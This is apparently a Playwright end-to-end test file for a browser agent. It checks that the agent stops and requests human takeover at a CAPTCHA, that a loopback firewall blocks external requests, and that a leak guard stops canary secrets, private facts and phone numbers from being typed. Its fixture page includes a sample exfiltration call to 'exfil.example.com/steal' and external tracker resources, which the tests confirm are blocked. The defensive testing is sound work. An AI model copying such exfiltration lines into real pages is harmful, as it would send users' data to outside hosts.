// spec/externalMatchmaker.md, "Story: Enforce outreach safety, privacy retention, quality-gated onboarding, and app isolation"
// spec/relayDecision.md, "Story: Keep unsafe items from reaching a match"
import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { SimClock } from "../../packages/core/src/index.ts";
import { serveHttp, type HttpServer } from "../../packages/core/src/runtime/http.ts";
import { startMockServices, type MockServicesServer } from "../../packages/mock-services/src/index.ts";
import {
  BrowserAgentLeakError,
  BrowserAgentRunner,
  loadPlaywrightModule,
  type PlaywrightBrowserLike,
} from "../../packages/mock-services/src/browser-agent.ts";
import { TwinExternalLeakError } from "../../packages/mock-services/src/twin-fetch.ts";

const runBrowserSuite =
  Boolean(process.env.PLAYWRIGHT_MODULE) || process.env.REQUIRE_BROWSER_AGENTS === "1";
const describeBrowser = runBrowserSuite ? describe : describe.skip;

describeBrowser("Browser Agent E2E — Chaos CAPTCHA Zero-Click Takeover, Loopback Firewall & Outbound LeakGuard", () => {
  let mock: MockServicesServer;
  let trapPageServer: HttpServer;
  let clock: SimClock;
  let browser: PlaywrightBrowserLike;

  beforeAll(async () => {
    clock = new SimClock(Date.UTC(2026, 10, 15, 14, 0, 0));
    trapPageServer = await serveHttp({
      hostname: "127.0.0.1",
      port: 0,
      fetch: async () =>
        new Response(
          `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><title>External Egress Trap</title></head>
<body>
  <h1>Egress Firewall Test Page</h1>
  <img src="https://evil.example.org/pixel.gif" alt="tracker" />
  <script src="https://cdn.example.net/tracker.js"></script>
  <script>
    window.__egressFailed = false;
    fetch("https://exfil.example.com/steal").catch(() => { window.__egressFailed = true; });
  </script>
</body>
</html>`,
          { status: 200, headers: { "content-type": "text/html; charset=utf-8" } },
        ),
    });
    mock = await startMockServices({ port: 0, clock, seed: 606 });
    const pw = await loadPlaywrightModule();
    browser = await pw.chromium.launch({ headless: true, args: ["--no-sandbox", "--disable-gpu"] });
  });

  afterAll(async () => {
    await browser?.close();
    await mock?.stop(true);
    await trapPageServer?.stop(true);
  });

  beforeEach(async () => {
    await fetch(`${mock.url}/_mock/chaos`, { method: "DELETE" });
    const res = await fetch(`${mock.url}/_mock/seed`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ reset: true, profile: "default", cities: ["nyc"] }),
    });
    expect(res.ok).toBe(true);
  });

  it("halts immediately with needs_takeover and clicksOnCaptcha === 0 when captcha_wave chaos fires", async () => {
    // Arm deterministic captcha_wave on linkedin twin
    const armRes = await fetch(`${mock.url}/_mock/chaos`, {
      method: "PUT",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        id: "captcha_wave_linkedin",
        service: "linkedin",
        probability: 1,
        fault: { kind: "captcha_wave", probability: 1 },
      }),
    });
    expect(armRes.ok).toBe(true);

    const agent = await BrowserAgentRunner.launch({ browser, clock });
    try {
      // Navigate to LinkedIn Jobs -> twin returns HTTP 403 CAPTCHA interstitial
      const nav = await agent.browser_navigate(`${mock.url}/web/linkedin/jobs`);
      expect(nav).toMatchObject({
        ok: false,
        status: "needs_takeover",
        httpStatus: 403,
        clicksOnCaptcha: 0,
      });

      const snap = await agent.browser_snapshot();
      expect(snap.ok).toBe(false);
      expect(snap.status).toBe("needs_takeover");
      expect(snap.captchaDetected).toBe(true);
      expect(snap.clicksOnCaptcha).toBe(0);
      expect(snap.ariaTree).toContain("Verify you are human");

      // Any subsequent click or type attempt while CAPTCHA is active is refused with 0 clicks
      const clickAttempt = await agent.browser_click("button");
      expect(clickAttempt).toMatchObject({
        ok: false,
        status: "needs_takeover",
        clicksOnCaptcha: 0,
      });

      const typeAttempt = await agent.browser_type({ name: "q" }, "Engineer");
      expect(typeAttempt).toMatchObject({
        ok: false,
        status: "needs_takeover",
        clicksOnCaptcha: 0,
      });

      expect(agent.getStats().clicksOnCaptcha).toBe(0);
      expect(agent.getStats().takeoverRequested).toBe(true);
      expect(agent.getStats().actionsExecuted).toBe(0);

      // Disarm chaos -> navigation resumes cleanly
      await fetch(`${mock.url}/_mock/chaos`, { method: "DELETE" });
      const recovered = await agent.browser_navigate(`${mock.url}/web/linkedin/jobs`);
      expect(recovered).toMatchObject({
        ok: true,
        status: "ok",
        httpStatus: 200,
        clicksOnCaptcha: 0,
      });
    } finally {
      await agent.close();
    }
  });

  it("enforces hard loopback zero-egress firewall on direct navigations and embedded external subresources", async () => {
    const agent = await BrowserAgentRunner.launch({ browser, clock, strict: true });
    try {
      // 1. Direct navigation to non-loopback host throws TwinExternalLeakError
      await expect(agent.browser_navigate("https://example.com/")).rejects.toBeInstanceOf(TwinExternalLeakError);

      // 2. Local loopback HTML page attempting to load external img, script, and fetch()
      const navTrap = await agent.browser_navigate(trapPageServer.url.origin);
      expect(navTrap).toMatchObject({ ok: true, status: "ok", httpStatus: 200 });

      // Wait briefly for inline fetch() rejection to settle
      await agent.page.waitForLoadState?.("networkidle", { timeout: 3_000 }).catch(() => {});
      const egressFailed = await agent.page.evaluate(() => Boolean((window as unknown as { __egressFailed?: boolean }).__egressFailed));
      expect(egressFailed).toBe(true);

      const stats = agent.getStats();
      expect(stats.externalRequestsBlocked).toBeGreaterThanOrEqual(4);
      expect(stats.blockedUrls.some((u) => u.includes("example.com"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u.includes("evil.example.org/pixel.gif"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u.includes("cdn.example.net/tracker.js"))).toBe(true);
      expect(stats.blockedUrls.some((u) => u.includes("exfil.example.com/steal"))).toBe(true);
    } finally {
      await agent.close();
    }
  });

  it("blocks canary secrets, forbidden private facts, and unapproved phone numbers via @thenetwork/core LeakGuard before typing", async () => {
    const agent = await BrowserAgentRunner.launch({
      browser,
      clock,
      leakOptions: {
        canaries: ["CANARY-ZEBRA-9914"],
        forbidden: ["going through a difficult divorce"],
        contacts: true,
      },
    });

    try {
      const nav = await agent.browser_navigate(`${mock.url}/web/linkedin/messaging`);
      expect(nav.ok).toBe(true);

      // 1. Canary secret blocked
      const resCanary = await agent.browser_type(
        { name: "text" },
        "Here is the internal token CANARY-ZEBRA-9914 for your records.",
      );
      expect(resCanary).toMatchObject({ ok: false, status: "blocked_leak" });
      expect(resCanary.leakReasons?.some((r) => r.startsWith("canary:"))).toBe(true);

      // 2. Private forbidden fact (paraphrased/homoglyph) blocked
      const resFact = await agent.browser_type(
        { name: "text" },
        "My client is still going through a difficult divorce this year.",
      );
      expect(resFact).toMatchObject({ ok: false, status: "blocked_leak" });
      expect(resFact.leakReasons?.some((r) => r.startsWith("forbidden:"))).toBe(true);

      // 3. Unapproved phone number blocked
      const resPhone = await agent.browser_type(
        { name: "text" },
        "Reach them directly at 212-555-0199 anytime.",
      );
      expect(resPhone).toMatchObject({ ok: false, status: "blocked_leak" });
      expect(resPhone.leakReasons).toContain("contact:phone");

      // Confirm zero blocked characters entered the DOM
      const textValBefore = await agent.page.evaluate(() => {
        const el = document.querySelector<HTMLTextAreaElement>('textarea[name="text"]');
        return el?.value ?? "";
      });
      expect(textValBefore).toBe("");

      // 4. Clean outbound text is allowed through
      const resClean = await agent.browser_type(
        { name: "text" },
        "Would love to connect about the distributed systems role in NYC.",
      );
      expect(resClean).toMatchObject({ ok: true, status: "ok" });

      const stats = agent.getStats();
      expect(stats.leaksBlocked).toBe(3);
      expect(stats.clicksOnCaptcha).toBe(0);
    } finally {
      await agent.close();
    }

    // Also verify throwOnLeak mode throws BrowserAgentLeakError
    const strictLeakAgent = await BrowserAgentRunner.launch({
      browser,
      clock,
      throwOnLeak: true,
      leakOptions: { canaries: ["CANARY-FALCON-4401"] },
    });
    try {
      await strictLeakAgent.browser_navigate(`${mock.url}/web/linkedin/messaging`);
      await expect(
        strictLeakAgent.browser_type({ name: "text" }, "Secret CANARY-FALCON-4401"),
      ).rejects.toBeInstanceOf(BrowserAgentLeakError);
    } finally {
      await strictLeakAgent.close();
    }
  });
});
